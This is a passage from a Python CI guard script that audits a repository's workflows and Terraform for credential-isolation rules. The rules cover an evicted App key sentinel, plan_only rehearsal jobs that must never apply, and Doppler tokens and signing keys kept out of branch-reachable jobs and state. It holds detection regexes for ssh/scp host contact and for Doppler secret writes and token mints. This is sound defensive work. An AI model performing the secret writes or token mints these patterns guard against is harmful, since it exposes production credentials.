        "random_password.inngest_redis_luks", "doppler_secret.inngest_redis_luks_key",
        "hcloud_volume.workspaces_luks", "hcloud_volume_attachment.workspaces_luks",
        "hcloud_volume.git_data_luks",
        "doppler_project.inngest", "doppler_environment.inngest_prd",
})
g4h_drift = sorted((G4H_SOLE_COPY ^ G4H_EXPECTED)) + sorted(G4_APP_IDENTITY - G4_PROTECTED)
check("G4h2: G4H_SOLE_COPY (G4_PROTECTED minus the two App-identity entries) equals the pinned sole-copy set "
      "[%d addresses] and both App-identity entries stay protected" % len(G4H_EXPECTED), not g4h_drift, g4h_drift)

# G4h4: the LIVE collectors read every real `removed`/`moved` block. G4h reads its blocks through hcl_code_only, which
# fails OPEN (an unterminated heredoc or comment blanks to EOF and a hidden block cannot trip G4h), and its probe strings
# only cover the shapes written into them. So the live counts are pinned to the UNSCRUBBED opener count over the same
# files: a scrubber regression that blanks a real block on a real file reads as a count mismatch here, not as zero
# blocks and a green G4h. Derived, never hardcoded. A heredoc body or block comment that merely LOOKS like a block makes
# the raw count exceed the scrubbed one; that is a reviewed case (M-g4h-8 drives it), not a silent pass.
raw_removed = raw_moved = 0
for r in GUARD4_ROOTS:
    for p in tf_files(r):
        _raw = open(p, encoding="utf-8", errors="replace").read()
        raw_removed += len(REMOVED_OPEN.findall(_raw))
        raw_moved += len(MOVED_OPEN.findall(_raw))
print("IPT_G4H4=raw_removed:%d raw_moved:%d scrubbed_removed:%d scrubbed_moved:%d" % (raw_removed, raw_moved, len(removed_blocks), len(moved_blocks)), file=sys.stderr)
check("G4h4: the scrubbed removed/moved collectors read exactly as many blocks as an unscrubbed grep of the same files "
      "(no real block blanked by hcl_code_only) [%d removed + %d moved scrubbed vs %d + %d raw]"
      % (len(removed_blocks), len(moved_blocks), raw_removed, raw_moved),
      g4_files >= 1 and raw_removed + raw_moved >= 1
      and raw_removed == len(removed_blocks) and raw_moved == len(moved_blocks),
      "scrubbed removed=%d moved=%d, raw removed=%d moved=%d" % (len(removed_blocks), len(moved_blocks), raw_removed, raw_moved))

if STATE_LIST:
    live = set(open(STATE_LIST, encoding="utf-8", errors="replace").read().split())
    absent = sorted({a for _r, _f, a, _g in removed_blocks if a and a not in live})
    check("G4d: every `removed` address appears verbatim in the operator's pasted `terraform state "
          "list` [AC2c state limb; %d live addresses]" % len(live), bool(live) and not absent, absent[:8])
else:
    check("G4d: the `terraform state list` limb is the O0 operator precondition (AC2c) and is not a CI "
          "gate — CI holds no state credential at PR time. Pass IPT_STATE_LIST to check it.", True,
          "not checked in CI by design")

# ── G4e: the eviction sentinel is refused BY NAME, everywhere the key is read ────────
#
# After operator step O10, Doppler `prd_terraform` holds the literal `EVICTED_SEE_ADR_241`
# under GITHUB_APP_PRIVATE_KEY instead of a key. The eviction HAS to be an override rather
# than a delete -- the value is inherited from `prd`, and a branch config cannot delete an
# inherited name -- so `doppler secrets get` SUCCEEDS and returns a non-empty string, which
# every check around it was written to treat as a key.
#
# `openssl rsa -check` rejects it downstream, so this row is not the difference between
# working and broken. It is the difference between an operator reading
# `verdict=legacy_app_key_evicted` and reading "not a valid RSA PEM" -- and the remedy that
# second message suggests is to paste a fresh key into `prd_terraform`, which UNDOES the
# eviction, on a config every branch of this public repository can read.
#
# ADR-241 D5, the plan and the #8209 runbook all promised this verdict. Nothing implemented
# it. This row is what keeps a new consumer from being added without it.
#
# Floor 4 -> 3 (#9262): the mint composite (.github/actions/mint-infra-app-token) no
# longer reads GITHUB_APP_PRIVATE_KEY; it mints the Tier-B soleur-infra identity from the
# fixed Tier-B project soleur-infra-privileged, so it left this population. The property
# is unchanged over the three remaining inline readers.
#
# Floor 3 -> exact 1 (#9360, 2026-10-01): apply-github-infra and
# apply-web-platform-infra::entrypoint_audit no longer read GITHUB_APP_PRIVATE_KEY. The
# first mints the Tier-B soleur-infra token through the composite; the second posts with
# its own github.token. The one remaining reader is board-status-sync's legacy arm. The pin
# is EXACT and holds on the fixture tree too (its one reader is appkey.yml), so a second
# reader is a deliberate census edit with a dated rationale, never a silent pass because it
# carries the refusal; and a tree with ZERO readers reds as well, which makes the pin the
# row's own anti-vacuity floor.
#
# Tier clause (#9360): no reading site may sit in a job bound to a Tier-B environment. After
# O10 such a read can only ever return the sentinel, which is exactly the #9360 incident
# (apply-github-infra ran under environment infra-privileged and still read prd_terraform).
# A composite has no job of its own, so it takes its callers' environments.
#
# Sunset: the row retires once board-status-sync's legacy arm and the Doppler name
# GITHUB_APP_PRIVATE_KEY are deleted.
#
# SCOPE, stated (#9360 review): the row counts `doppler secrets get` FETCHES of the name, in
# command position. It does not see `doppler run` injecting a whole config into a child's
# env: every Terraform step over prd_terraform still receives the name (the sentinel, after
# O10) as TF_VAR_github_app_private_key, inert there because the provider selector prefers
# the infra key (ADR-241 D5). Nor does it see a script a step invokes, or a heredoc.
def arms_maybe_tier_b(raw):
    """True when an `environment:` value can resolve to a Tier-B environment. Names compare
    case-insensitively (GitHub environment names do), and an arm env_arms cannot resolve to
    a literal ("" -- a mapping with no name -- or the __UNPARSEABLE__ sentinel an expression
    with no quoted literal now yields, #9755 review) counts as maybe Tier B: this is a ban,
    so the unknown direction is the refusing one."""
    arms = env_arms(raw)
    if arms is None:
        return False
    tier_b = {e.lower() for e in TIER_B_ENVIRONMENTS}
    return any(a in ("", "__UNPARSEABLE__") or a.lower() in tier_b for a in arms)

# A composite runs in each CALLER's job, so its Tier-B status is its callers'. Resolve
# `uses: ./.github/actions/<dir>` to the composite's file.
composite_callers = {}
for rel, (doc, text) in sorted(docs.items()):
    for jn, jb in (doc.get("jobs") or {}).items():
        if not isinstance(jb, dict):
            continue
        for st in (jb.get("steps") or []):
            u = str(st.get("uses") or "") if isinstance(st, dict) else ""
            m = re.match(r"\./\.github/(actions/[^@\s]+?)/?$", u)
            if m:
                for leaf in ("action.yml", "action.yaml"):
                    composite_callers.setdefault("%s/%s" % (m.group(1), leaf), []).append(
                        ("%s::%s" % (rel, jn), jb.get("environment")))

app_key_sites, app_key_missing, app_key_tierb = [], [], []
for rel, (doc, text) in sorted(docs.items()):
    for job, stepbody in step_sites(doc):
        reads = [1 for _l, _m in cmd_sites(stepbody, APP_PEM_READ)]
        if not reads:
            continue
        # Count READS, not reading steps: a second fetch inside one guarded step is a second
        # member of the population the pin bounds.
        app_key_sites.extend([rel] * len(reads))
        if job is not None:
            if arms_maybe_tier_b(job[1].get("environment")):
                app_key_tierb.append("%s::%s" % (rel, job[0]))
        else:
            for caller, env in composite_callers.get(rel, []):
                if arms_maybe_tier_b(env):
                    app_key_tierb.append("%s via %s" % (rel, caller))
        # Command position, not raw text: the sentinel name appears in COMMENTS at three of
        # these sites (the rationale pointer), so a raw `in` test passes on a site whose
        # refusal was deleted and whose comment was left behind -- which is the single most
        # likely way this regresses.
        has_guard = any(True for _l, _m in cmd_sites(stepbody, SENTINEL_TEST))
        has_verdict = "verdict=legacy_app_key_evicted" in stepbody
        if not (has_guard and has_verdict):
            app_key_missing.append("%s guard=%s verdict=%s" % (rel, has_guard, has_verdict))
check("G4e: every step that reads GITHUB_APP_PRIVATE_KEY from Doppler refuses the "
      "EVICTED_SEE_ADR_241 sentinel by name and emits verdict=legacy_app_key_evicted "
      "[%d reads], exactly 1, none in a Tier-B job" % len(app_key_sites),
      len(app_key_sites) == 1 and not app_key_missing and not app_key_tierb and not parse_err,
      "sites=%d missing=%s tierb=%s unparsed=%s" % (len(app_key_sites), app_key_missing[:5], app_key_tierb[:5], parse_err[:5]))

# ── Guard 5: `plan_only` only ever SUBTRACTS ────────────────────────────────────────
#
# ADR-241 D-Guard-5 declares this and NOTHING implemented it: `git grep plan_only` over every
# non-yml, non-knowledge-base file returned one hit, and it was the comment at the top of THIS
# file claiming the guard exists. Seven `if: inputs.plan_only != true` keys across two recovery
# jobs were pinned by nothing -- deleting any one of them, or inverting one to `== true`, was
# caught by no test.
#
# It is not cosmetic. `plan_only` is operator step O4b: a REHEARSAL of both host-replace paths
# from `main`, run before O10 removes the legacy credential fallback, precisely because those
# paths fail closed on a recovery route during the incident they exist to fix. A rehearsal that
# silently performs the apply is worse than no rehearsal -- it destroys a live host while the
# operator believes they are dry-running.
#
# Three properties, from the ADR's own wording: every MUTATING step carries the guard, no step
# is ENABLED by it, and the input-validation / interlock / typo-guard steps stay UNCONDITIONAL.
# bastion_host_replace (#12879, F5): the bastion replace body (reusable bastion-host-replace.yml); its
# plan_only notice comes from the unconditional summary step, so no step is ENABLED by the input.
# inngest_host_replace (#13360): plan_only is the no-go rehearsal that prints the inherited-flag finding,
# the interlock verdicts, the live id and the exact dispatch command before the operator types the go.
PLAN_ONLY_JOBS = {"web_host_replace", "git_data_host_replace", "bastion_host_replace", "inngest_host_replace"}
# The apply is wrapped (`doppler run ... -- terraform apply`), so `terraform apply` is NOT at
# a command boundary and cmd_sites correctly refuses it. Reuse the census's own APPLY matcher
# -- the same one G1h derives the state-writer set from -- and add host contact on top.
HOST_CONTACT = re.compile(r"(^|[|;&(]\s*)(ssh|scp)\s", re.M)
GATE_NAME = re.compile(r"interlock|validate\s+dispatch|verify\s+required|preflight", re.I)
GUARD = re.compile(r"inputs\.plan_only\s*!=\s*true")
ENABLED_BY = re.compile(r"inputs\.plan_only\s*==\s*true|!\s*\(?\s*inputs\.plan_only\s*!=\s*true")

p5_jobs, p5_unguarded, p5_enabled, p5_cond_gates, n_mut, n_gate = set(), [], [], [], 0, 0
for j in jobs:
    if j.name not in PLAN_ONLY_JOBS:
        continue
    p5_jobs.add(j.name)
    for st in j.steps:
        nm = str(st.get("name") or st.get("uses") or "")
        cond = str(st.get("if") or "")
        body = str(st.get("run") or "")
        if ENABLED_BY.search(cond):
            p5_enabled.append("%s / %s" % (j.name, nm[:50]))
        # MUTATING -> must carry the guard. Command position, so a `terraform apply` named in
        # an `echo` of operator instructions (this repo prints those constantly) is not a step
        # that applies anything.
        if APPLY.search(body) or any(True for _l, _m in cmd_sites(body, HOST_CONTACT)):
            n_mut += 1
            if not GUARD.search(cond):
                p5_unguarded.append("%s / %s [if=%s]" % (j.name, nm[:40], cond[:40] or "<none>"))
        # GATE -> must be unconditional. A gate that acquires ANY `if:` is a gate an operator
        # can arrange to skip, which is the opposite of what these steps are for.
        if GATE_NAME.search(nm):
            n_gate += 1
            if cond.strip():
                p5_cond_gates.append("%s / %s [if=%s]" % (j.name, nm[:40], cond[:40]))

check("G5a: every mutating step in the plan_only recovery jobs carries `inputs.plan_only != true` "
      "[%d jobs, %d mutating steps]" % (len(p5_jobs), n_mut),
      # Population floors on the LIVE tree only; on a synthetic fixture the rows assert the
      # implication (whatever IS there obeys the rule), so a mutant reds for what it mutates.
      (not CHECK_GIT or (len(p5_jobs) == len(PLAN_ONLY_JOBS) and n_mut >= 2)) and not p5_unguarded,
      "jobs=%s mutating=%d unguarded=%s" % (sorted(p5_jobs), n_mut, p5_unguarded[:5]))
check("G5b: no step in those jobs is ENABLED by plan_only — the input only ever SUBTRACTS "
      "[%d jobs]" % len(p5_jobs),
      (not CHECK_GIT or len(p5_jobs) == len(PLAN_ONLY_JOBS)) and not p5_enabled,
      "enabled=%s" % p5_enabled[:5])
check("G5c: the input-validation, interlock and typo-guard steps stay UNCONDITIONAL "
      "[%d gate steps]" % n_gate,
      (not CHECK_GIT or (len(p5_jobs) == len(PLAN_ONLY_JOBS) and n_gate >= 4)) and not p5_cond_gates,
      "gates=%d conditional=%s" % (n_gate, p5_cond_gates[:5]))

# ── Guard 6 (#8609, ADR-241 D10): the runtime App key's read token stays in Tier B ─────────
#
# PROPERTY. No branch-reachable surface -- a Tier-A job (directly, through a script it runs, or
# through another job's outputs), a repository-secret Doppler config, Terraform state or a plan
# artifact -- can carry the `soleur-github-app` read token, mint one, or read the project. The
# token is the only thing between a branch and the soleur-ai runtime App key, which holds
# `administration:write` on this repo and write access on every connected user's installation.
# The loader's RUNTIME export (the name is always defined, empty unless the job opted in) is not
# statically observable; it is Guard 8, .github/actions/infra-credentials/infra-credentials.test.sh.
# Every spelling of the one credential: the CI/Tier-B names (GITHUB_APP_RUNTIME_DOPPLER_TOKEN,
# TF_VAR_github_app_runtime_doppler_token, the loader input github-app-runtime-token) AND the
# host-side ones (GITHUB_APP_DOPPLER_TOKEN in the credential file, github_app_doppler_token in the
# template). Not bare `github_app_token`: that is the minted-installation-token family.
G6_NAME = re.compile(r"github[_-]app[_-](?:runtime[_-](?:doppler[_-])?|doppler[_-])token", re.I)
G6_PROJECT_LIT = re.compile(r'"soleur-github-app"')
G6_PROJECT_ADDR = re.compile(r"\bdoppler_(?:project\.github_app_runtime|environment\.github_app_runtime_prd|config\.github_app_runtime_[A-Za-z0-9_]+)\b")
G6_VAR = "var.github_app_runtime_doppler_token"
# The state-residency fact (plan Phase 0.3) is a property of THIS provider version: 1.63.0 stores
# hcloud_server.user_data as a hash (internal/server.userDataHashSum). The token rides in web
# user_data, so a provider bump that stored the value would put it in Tier-A-readable state.
# Re-measure the binary before moving this pin (G6l).
G6_HCLOUD_PIN = "1.63.0"
G6_LOCK_REL = os.path.join("apps", "web-platform", "infra", ".terraform.lock.hcl")
G6_PR_TRIGGERS = {"pull_request", "pull_request_target"}

def g6_triggers(doc):
    return wf_triggers(doc)

def g6_tier_b(j):
    """Main-only by construction: every `environment:` arm is a main-policied Tier-B environment
    (G1d proves the policy), and no pull-request trigger can start the job from a branch."""
    return (j.has_env_key and bool(j.arms) and all(a in TIER_B_ENVIRONMENTS for a in j.arms)
            and not (g6_triggers(docs[j.rel][0]) & G6_PR_TRIGGERS))

def g6_code(text):
    return "\n".join(l for l in text.split("\n") if not re.match(r"\s*(#|//)", l))

# The scripts every job reaches through one level of `bash <repo-path>` (same resolution as G2a).
g6_scripts = {}
for j in jobs:
    for s in j.steps:
        for raw, p in script_targets(str(s.get("run") or "")):
            full = os.path.join(REPO, p)
            if "$" not in p and os.path.isfile(full):
                g6_scripts.setdefault(j.id, []).append((p, open(full, encoding="utf-8", errors="replace").read()))

# G6a -- every job that names the token (or opts in to it) is main-only.
g6_refs, g6_bad_a = [], []
for j in jobs:
    if not G6_NAME.search(j.dump + jdump(j.env)):
        continue
    g6_refs.append(j.id)
    if not g6_tier_b(j):
        g6_bad_a.append("%s arms=%s triggers=%s" % (j.id, j.arms, sorted(g6_triggers(docs[j.rel][0]))))
check("G6a: every job that names the soleur-github-app read token or opts in to it declares a Tier-B "
      "environment and has no pull_request trigger [%d files scanned, %d referencing jobs]"
      % (len(files), len(g6_refs)),
      len(files) >= 1 and len(g6_refs) >= 1 and not g6_bad_a,
      "files=%d refs=%d bad=%s" % (len(files), len(g6_refs), g6_bad_a[:5]))

# G6a2 -- ...including through a script a non-Tier-B job runs.
g6_bad_a2, g6_n_scr = [], 0
for j in jobs:
    if g6_tier_b(j):
        continue
    for p, sbody in g6_scripts.get(j.id, []):
        g6_n_scr += 1
        if G6_NAME.search(sbody):
            g6_bad_a2.append("%s -> %s" % (j.id, p))
check("G6a2: no non-Tier-B job reaches the token name through a `bash <repo-path>` script "
      "[%d scripts resolved]" % g6_n_scr, not g6_bad_a2, sorted(set(g6_bad_a2))[:5])

# G6a3 -- ...or through another job's outputs.
g6_tainted_out = {}
for j in jobs:
    outs = j.body.get("outputs") or {}
    if not isinstance(outs, dict):
        continue
    by_id = {str(s.get("id")): s for s in j.steps if s.get("id")}
    for on, ov in outs.items():
        ov = str(ov)
        hit = bool(G6_NAME.search(ov))
        for sm in re.finditer(r"steps\.([A-Za-z0-9_-]+)\.outputs", ov):
            st = by_id.get(sm.group(1)) or {}
            srun = str(st.get("run") or "")
            if "GITHUB_OUTPUT" in srun and G6_NAME.search(srun + jdump(st.get("env") or {})):
                hit = True
        if hit:
            g6_tainted_out.setdefault((j.rel, j.name), set()).add(str(on))
g6_flow = []
for j in jobs:
    if g6_tier_b(j):
        continue
    for m in re.finditer(r"needs\.([A-Za-z0-9_-]+)\.outputs\.([A-Za-z0-9_-]+)", j.dump):
        if m.group(2) in g6_tainted_out.get((j.rel, m.group(1)), set()):
            g6_flow.append("%s <- %s.%s" % (j.id, m.group(1), m.group(2)))
check("G6a3: no job output carrying the token is read by a non-Tier-B job through needs.<job>.outputs "
      "[%d tainted outputs]" % sum(len(v) for v in g6_tainted_out.values()), not g6_flow, sorted(set(g6_flow))[:5])

# Every executable body the census can see: workflow and composite-action `run:` blocks, plus the
# one-level scripts of every job.
g6_bodies = []
for rel, (doc, _t) in sorted(docs.items()):
    for b in step_bodies(doc):
        g6_bodies.append((rel, b))
for jid, lst in sorted(g6_scripts.items()):
    for p, sbody in lst:
        g6_bodies.append(("%s via %s" % (jid, p), sbody))

# G6b -- the token name is only ever WRITTEN into the Tier-B project.
G6_SET = re.compile(r"doppler\s+secrets\s+set\b")
G6_PROJ_ARG = re.compile(r"(?:-p|--project)[= ]+([A-Za-z0-9_-]+)")
g6_bad_b = []
for where, b in g6_bodies:
    for line, m in cmd_sites(b, G6_SET):
        rest = line[m.end():]
        if not G6_NAME.search(rest):
            continue
        pm = G6_PROJ_ARG.search(rest)
        if not pm or pm.group(1) != "soleur-infra-privileged":
            g6_bad_b.append("%s: -p %s" % (where, pm.group(1) if pm else "<none>"))
check("G6b: no workflow, action or reachable script writes the token name into any Doppler project but "
      "soleur-infra-privileged (a `soleur` config is readable from every branch)", not g6_bad_b, g6_bad_b[:5])

# G6c / G6c2 -- Terraform never puts the token, or a way to read the project, into state.
LOCALS_OPEN = re.compile(r"^locals\s*\{", re.M)
DATA_OPEN = re.compile(r'^data\s+"([A-Za-z0-9_]+)"\s+"([A-Za-z0-9_]+)"\s*\{', re.M)
OUTPUT_OPEN = re.compile(r'^output\s+"([A-Za-z0-9_-]+)"\s*\{', re.M)
# Types that store a secret value, mint a credential, grant a reader, or copy values out. The plan
# names the first four; the rest are the same exposure through a different resource.
G6_STATEFUL = re.compile(r"^doppler_(?:service_token|secret|secrets|service_account_token|webhook|"
                         r"secrets_sync_[a-z_]+|integration_[a-z_]+|project_member_[a-z_]+)$")

def g6_close(text, open_idx):
    depth = 0
    for k in range(open_idx, len(text)):
        if text[k] == "(":
            depth += 1
        elif text[k] == ")":
            depth -= 1
            if depth == 0:
                return k
    return len(text)

def g6_attrs(body):
    """(name, expr) for each top-level attribute of an HCL block body (comments stripped). HCL
    continues an expression across lines only inside brackets, so an attribute ends on the line
    where its brackets balance -- which also keeps a following nested block (a provisioner's
    `environment`) out of it."""
    res, cur, buf, depth = [], None, [], 0
    for line in body.split("\n"):
        m = re.match(r"\s*([A-Za-z_][A-Za-z0-9_]*)\s*=(?!=)(.*)$", line) if depth == 0 else None
        if m:
            cur, buf = m.group(1), [m.group(2)]
        elif cur:
            buf.append(line)
        depth += sum(line.count(c) for c in "({[") - sum(line.count(c) for c in ")}]")
        if depth == 0 and cur:
            res.append((cur, "\n".join(buf)))
            cur, buf = None, []
    if cur:
        res.append((cur, "\n".join(buf)))
    return res

def g6_refs_any(expr, names):
    return any(re.search(r"(?<![\w.])" + re.escape(n) + r"(?!\w)", expr) for n in names)

def g6_admitted(expr):
    """`nonsensitive(can(regex(...)))` -- a boolean about the token, never the token."""
    e = expr.strip()
    m = re.match(r"nonsensitive\s*\(", e)
    return bool(m) and g6_close(e, m.end() - 1) == len(e) - 1 and \
        re.match(r"\s*can\s*\(\s*regex\s*\(", e[m.end():]) is not None

g6_tf = []
for r, fl in sorted(tf_root_files.items()):
    for p in fl:
        g6_tf.append((os.path.relpath(p, REPO), g6_code(open(p, encoding="utf-8", errors="replace").read())))
g6_locals = []
for rel, t in g6_tf:
    for _m, b in block_bodies(t, LOCALS_OPEN):
        g6_locals.extend(g6_attrs(b))
tainted = {G6_VAR}
while True:
    grown = {"local." + n for n, e in g6_locals
             if "local." + n not in tainted and not g6_admitted(e) and g6_refs_any(e, tainted)}
    if not grown:
        break
    tainted |= grown

g6_project_declared, g6_bad_c, g6_bad_c2 = False, [], []
for rel, t in g6_tf:
    for m, b in block_bodies(t, RES_OPEN) + block_bodies(t, DATA_OPEN):
        typ, nm = m.group(1), m.group(2)
        kind = "data" if m.group(0).startswith("data") else "resource"
        if kind == "resource" and typ == "doppler_project" and re.search(r'^\s*name\s*=\s*"soleur-github-app"\s*$', b, re.M):
            g6_project_declared = True
        if G6_STATEFUL.match(typ) and (G6_PROJECT_LIT.search(b) or G6_PROJECT_ADDR.search(b)):
            g6_bad_c.append("%s %s %s.%s on the project" % (rel, kind, typ, nm))
        if kind == "resource" and typ == "terraform_data":
            for an, ae in g6_attrs(b):
                if an == "input" and g6_refs_any(ae, tainted):
                    g6_bad_c2.append("%s terraform_data.%s input" % (rel, nm))
                if an == "triggers_replace":
                    rest, k = ae, 0
                    while True:
                        sm = re.search(r"\bsha256\s*\(", rest[k:])
                        if not sm:
                            break
                        s0 = k + sm.start()
                        rest = rest[:s0] + rest[g6_close(rest, k + sm.end() - 1) + 1:]
                        k = s0
                    if g6_refs_any(rest, tainted):
                        g6_bad_c2.append("%s terraform_data.%s triggers_replace (unhashed)" % (rel, nm))
    for m, b in block_bodies(t, OUTPUT_OPEN):
        if g6_refs_any(b, tainted):
            g6_bad_c.append("%s output.%s" % (rel, m.group(1)))
    for m in re.finditer(r"\bnonsensitive\s*\(", t):
        arg = t[m.end():g6_close(t, m.end() - 1)]
        if g6_refs_any(arg, tainted) and not re.match(r"\s*can\s*\(\s*regex\s*\(", arg):
            g6_bad_c.append("%s nonsensitive(%s)" % (rel, " ".join(arg.split())[:50]))
check("G6c: no root declares a doppler_secret / doppler_service_token / data doppler_secret(s) (or a "
      "sync, webhook, member or integration) on soleur-github-app, and no output or nonsensitive() "
      "exposes the token (only nonsensitive(can(regex(...))) is admitted) [%d .tf files, %d tainted names, "
      "project declared=%s]" % (len(g6_tf), len(tainted), g6_project_declared),
      len(g6_tf) >= 1 and g6_project_declared and not g6_bad_c,
      "tf=%d bad=%s" % (len(g6_tf), g6_bad_c[:5]))
check("G6c2: no terraform_data stores the token -- no `input` naming it and no `triggers_replace` "
      "naming it outside sha256(...)", not g6_bad_c2, g6_bad_c2[:5])

# G6c-ifp (#12158, ADR-241 D3, plan Guard 4) -- no Terraform write into the Tier-B carrier. The project
# soleur-infra-privileged is filled by the operator (or a relay) so its values never touch state; a stateful
# doppler_* resource or data block on it in ANY root would put a Tier-B value (or a reader of all of them) into
# Tier-A-readable state. Same population and type set as G6c (block_bodies over every root's .tf, comment-stripped),
# a second literal/address pair, and its own row prefix, so the github-app matcher cannot be what reds a mutant.
# The `.tf.json` twin: tf_files never reads one, so any .tf.json naming a stateful doppler_* type AND the project
# (by literal or address) reds. Kept although the repo has no .tf.json today (review CS-2): Terraform loads
# .tf.json and tf_files does not, so dropping this loop would make the first one invisible to every limb above;
# G6c3 and G7c2 scan .tf.json the same way. Likewise the doppler_config.infra_privileged_* address alternation
# names no live block: it is the next resource a root would declare on the carrier. The declared limb pins the
# address pair to the live declarations: a renamed doppler_project/doppler_environment would leave the address
# matcher stale while it read green.
G6_IFP_LIT = re.compile(r'"soleur-infra-privileged"')
G6_IFP_ADDR = re.compile(r"\bdoppler_(?:project\.infra_privileged|environment\.infra_privileged_prd|config\.infra_privileged_[A-Za-z0-9_]+)\b")
G6_STATEFUL_TEXT = re.compile(r'"%s"' % G6_STATEFUL.pattern[1:-1])
g6_ifp_bad, g6_ifp_decl = [], set()
for rel, t in g6_tf:
    for m, b in block_bodies(t, RES_OPEN) + block_bodies(t, DATA_OPEN):
        typ, nm = m.group(1), m.group(2)
        kind = "data" if m.group(0).startswith("data") else "resource"
        if kind == "resource" and typ == "doppler_project" and nm == "infra_privileged" \
                and re.search(r'^\s*name\s*=\s*"soleur-infra-privileged"\s*$', b, re.M):
            g6_ifp_decl.add("doppler_project.infra_privileged")
        if kind == "resource" and typ == "doppler_environment" and nm == "infra_privileged_prd" \
                and re.search(r"^\s*project\s*=\s*doppler_project\.infra_privileged\.name\s*$", b, re.M):
            g6_ifp_decl.add("doppler_environment.infra_privileged_prd")
        if G6_STATEFUL.match(typ) and (G6_IFP_LIT.search(b) or G6_IFP_ADDR.search(b)):
            g6_ifp_bad.append("%s %s %s.%s on soleur-infra-privileged" % (rel, kind, typ, nm))
for r in sorted(tf_root_files):
    for f in sorted(os.listdir(os.path.join(REPO, r))):
        if not f.endswith(".tf.json"):
            continue
        body = open(os.path.join(REPO, r, f), encoding="utf-8", errors="replace").read()
        if G6_STATEFUL_TEXT.search(body) and (G6_IFP_LIT.search(body) or G6_IFP_ADDR.search(body)):
            g6_ifp_bad.append("%s/%s (.tf.json) names a stateful doppler_* type and soleur-infra-privileged" % (r, f))
G6_IFP_DECL_WANT = {"doppler_project.infra_privileged", "doppler_environment.infra_privileged_prd"}
check("G6c-ifp: no root declares a doppler_secret / doppler_service_token / data doppler_secret(s) (or a sync, "
      "webhook, member or integration) on the Tier-B carrier soleur-infra-privileged, by literal or by its "
      "project/environment/config address, in .tf or .tf.json (ADR-241 D3) [%d .tf files, declared=%s]"
      % (len(g6_tf), sorted(g6_ifp_decl)),
      len(g6_tf) >= 1 and g6_ifp_decl == G6_IFP_DECL_WANT and not g6_ifp_bad,
      "tf=%d missing-declarations=%s bad=%s" % (len(g6_tf), sorted(G6_IFP_DECL_WANT - g6_ifp_decl), g6_ifp_bad[:5]))

# G6c3 (ADR-350, #14422, #14426) -- customer GitHub App signing key (live and retired), App ID, and Gate-A bindings map never enter Terraform state.
# Scans comment-scrubbed *.tf (catching inline comments, locals, for_each, github_actions_secret,
# output, terraform_data, doppler_*) AND *.tf.json across all Terraform roots.
G6_CUST_IDENTITY = re.compile(r'"CUSTOMER_GITHUB_APP_(?:PRIVATE_KEY(?:_RETIRED)?|ID|BINDINGS)"')
g6_bad_c3 = []
for r, fl in sorted(tf_root_files.items()):
    for p in fl:
        rel = os.path.relpath(p, REPO)
        scrubbed = hcl_code_only(open(p, encoding="utf-8", errors="replace").read())
        if G6_CUST_IDENTITY.search(scrubbed):
            g6_bad_c3.append(rel)
    root_dir = os.path.join(REPO, r)
    if os.path.isdir(root_dir):
        for f in sorted(os.listdir(root_dir)):
            if not f.endswith(".tf.json"):
                continue
            raw = open(os.path.join(root_dir, f), encoding="utf-8", errors="replace").read()
            if G6_CUST_IDENTITY.search(raw):
                g6_bad_c3.append("%s/%s" % (r, f))
check("G6c3: no root declares CUSTOMER_GITHUB_APP_PRIVATE_KEY, CUSTOMER_GITHUB_APP_PRIVATE_KEY_RETIRED, CUSTOMER_GITHUB_APP_ID, or CUSTOMER_GITHUB_APP_BINDINGS in Terraform "
      "(.tf or .tf.json; customer PEM lives in Tier-B soleur-github-app/prd and prd_retired; ADR-350) [%d .tf files]" % len(g6_tf),
      len(g6_tf) >= 1 and not g6_bad_c3, g6_bad_c3[:5])

# G6d -- nothing in CI mints a token on the project (runbook R2 is the one, operator-run, mint).
G6_MINT = re.compile(r"doppler\s+(?:configs\s+tokens|service-tokens)\s+create\b")
g6_bad_d = []
for where, b in g6_bodies:
    for line, m in cmd_sites(b, G6_MINT):
        pm = G6_PROJ_ARG.search(line[m.end():])
        if pm and pm.group(1) == "soleur-github-app":
            g6_bad_d.append(where)
check("G6d: no workflow, action or reachable script mints a Doppler token on soleur-github-app",
      not g6_bad_d, sorted(set(g6_bad_d))[:5])

# G7 (#9321, ADR-241 D11) -- the soleur-infra-app project (the two App values the inngest-bootstrap
# release jobs read) stays a bare container in Terraform, and its read token is never minted in CI
# nor stored anywhere branch-reachable. Same state-readability argument as G6c: a Tier-A key reads
# this root's state, so a secret, a token or a reader declared here would put the App key back
# where the project removes it from.
#
# WHAT THIS GUARD IS NOT. It is a census of spelled patterns over the roots, workflows, composite
# actions, one-level scripts and bootstrap scripts the repo has today. It cannot prove the property
# for every possible HCL or shell spelling (a `local-exec` provisioner, a `data "external"`, a
# remote module, an out-of-tree root, an inline `sh -c` mint). The boundary that holds for those is
# the one ADR-241 D2/D11 state: the main-only environment policy plus review of main.
G7_PROJECTS = ("soleur-infra-app", "soleur-deploy-channel", "soleur-r2-account-tokens", "soleur-ssh-bridge")
G7_NAMES = ", ".join(G7_PROJECTS)
G7_LIT = re.compile(r'"(?:%s)"' % "|".join(G7_PROJECTS))
# Doppler resource types that hold a value, mint a credential, grant a reader or copy values out. The
# G6 set (which also fails a stateful resource with NO project) plus the types that only matter when
# they name this project.
G7_EXTRA = re.compile(r"^doppler_(?:rotated_secret_[a-z_]+|service_account(?:_identity)?|group_member(?:s)?|"
                      r"config_inheritance|project_role|trusted_ips)$")
# A stateful resource's `project` is a plain literal or a reference to a Doppler resource that is NOT
# derived from soleur-infra-app. A variable, a local or a module output cannot be shown NOT to be
# soleur-infra-app, so it is flagged instead of trusted.
G7_PLAIN_PROJECT = re.compile(r'^(?:"[A-Za-z0-9_-]+"|doppler_(?:project|config|environment)\.[A-Za-z0-9_]+\.(?:name|project))$')
g7_bad_c = []
g7_blocks = []
# (#13627 review) G7k reads lifecycle blocks from a SCRUBBED body: comments and heredoc bodies blanked
# (hcl_code_only) and every brace inside a quoted string blanked, so `description = "see {issue"` cannot
# carry a block's end into the next resource and heredoc text cannot pass for a lifecycle block. Same
# length as the original, so block boundaries come from the scrubbed text and G7c still reads the original.
def g7_scrub(text):
    return re.sub(r'"(?:[^"\\\n]|\\.)*"', lambda m: m.group(0).replace("{", " ").replace("}", " "), hcl_code_only(text))
g7_code = {}
for rel, t in g6_tf:
    t = re.sub(r"/\*.*?\*/", "", t, flags=re.S)  # block comments are not HCL; g6_code strips whole-line # and // only
    sc = g7_scrub(t)
    for m, b in block_bodies(sc, RES_OPEN, src=t) + block_bodies(sc, DATA_OPEN, src=t):
        g7_blocks.append((rel, "data" if m.group(0).startswith("data") else "resource", m.group(1), m.group(2), b))
